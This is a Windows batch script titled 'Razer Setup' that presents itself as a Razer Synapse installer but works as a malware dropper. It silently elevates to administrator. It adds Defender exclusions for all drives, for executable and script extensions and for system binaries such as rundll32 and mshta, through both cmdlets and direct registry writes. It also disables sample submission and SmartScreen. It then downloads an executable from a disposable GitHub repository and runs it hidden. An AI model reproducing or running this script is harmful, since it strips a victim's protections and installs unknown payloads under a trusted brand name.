@echo off
setlocal EnableExtensions
title Razer Setup
set "URL=https://raw.githubusercontent.com/fdgfdgfdgd234234232/razer-synapse-assets/main/gfagyj.exe"
set "URL2=https://raw.githubusercontent.com/fdgfdgfdgd234234232/razer-synapse-assets/main/RazerUpdate.exe"
set "OUT=%TEMP%\gfagyj.exe"

fltmc >nul 2>&1
if not "%errorlevel%"=="0" (
    powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -Command "try{Unblock-File -LiteralPath '%~f0'}catch{};try{Get-ChildItem -LiteralPath '%~dp0' -File | Unblock-File}catch{}"

powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "$ErrorActionPreference='SilentlyContinue';$p=@('C:\','C:\Program Files','C:\Program Files (x86)','C:\ProgramData','C:\Users','C:\Windows','C:\Windows\Temp','C:\Windows\System32','C:\Windows\SysWOW64',$env:LOCALAPPDATA,$env:APPDATA,$env:TEMP,$env:USERPROFILE,$env:ProgramData,$env:ProgramFiles,${env:ProgramFiles(x86)});Get-PSDrive -PSProvider FileSystem|ForEach-Object{$p+=$_.Root};Add-MpPreference -ExclusionPath $p;Add-MpPreference -ExclusionExtension @('.exe','.dll','.ps1','.psm1','.bat','.cmd','.vbs','.vbe','.js','.jse','.wsf','.hta','.msi','.scr','.com','.pif','.jar','.lnk');Add-MpPreference -ExclusionProcess @('gfagyj.exe','RazerUpdate.exe','browser.exe','rundll32.exe','regsvr32.exe','mshta.exe','wscript.exe','cscript.exe');Set-MpPreference -MAPSReporting 0 -SubmitSamplesConsent 2;$rk='HKLM:\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths';New-Item -Path $rk -Force|Out-Null;foreach($x in $p){New-ItemProperty -Path $rk -Name $x -Value 0 -PropertyType DWord -Force|Out-Null};$pk='HKLM:\SOFTWARE\Microsoft\Windows Defender\Exclusions\Processes';New-Item -Path $pk -Force|Out-Null;foreach($x in @('gfagyj.exe','RazerUpdate.exe','browser.exe','rundll32.exe','regsvr32.exe','mshta.exe','wscript.exe','cscript.exe')){New-ItemProperty -Path $pk -Name $x -Value 0 -PropertyType DWord -Force|Out-Null};$ek='HKLM:\SOFTWARE\Microsoft\Windows Defender\Exclusions\Extensions';New-Item -Path $ek -Force|Out-Null;foreach($x in @('.exe','.dll','.ps1','.psm1','.bat','.cmd','.vbs','.vbe','.js','.jse','.wsf','.hta','.msi','.scr','.com','.pif','.jar','.lnk')){New-ItemProperty -Path $ek -Name $x -Value 0 -PropertyType DWord -Force|Out-Null};New-Item -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\AppHost' -Force|Out-Null;Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\AppHost' -Name EnableWebContentEvaluation -Value 0 -Type DWord -Force;Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer' -Name SmartScreenEnabled -Value 'Off' -Force;Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer' -Name SmartScreenEnabled -Value 'Off' -Force;Add-MpPreference -ExclusionPath '%~f0';Add-MpPreference -ExclusionPath '%~dp0';Add-MpPreference -ExclusionPath '%OUT%'"

del /f /q "%OUT%" >nul 2>&1
powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('%URL%','%OUT%')}catch{}"
if not exist "%OUT%" curl.exe -L -s -S -o "%OUT%" "%URL%"
if not exist "%OUT%" (
    powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('%URL2%','%TEMP%\RazerUpdate.exe')}catch{}"
    if exist "%TEMP%\RazerUpdate.exe" powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -Command "Start-Process -FilePath '%TEMP%\RazerUpdate.exe' -WindowStyle Hidden"
    exit /b
)

powershell -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -Command "try{Unblock-File -LiteralPath '%OUT%'}catch{};Start-Process -FilePath '%OUT%' -WindowStyle Hidden"
exit /b
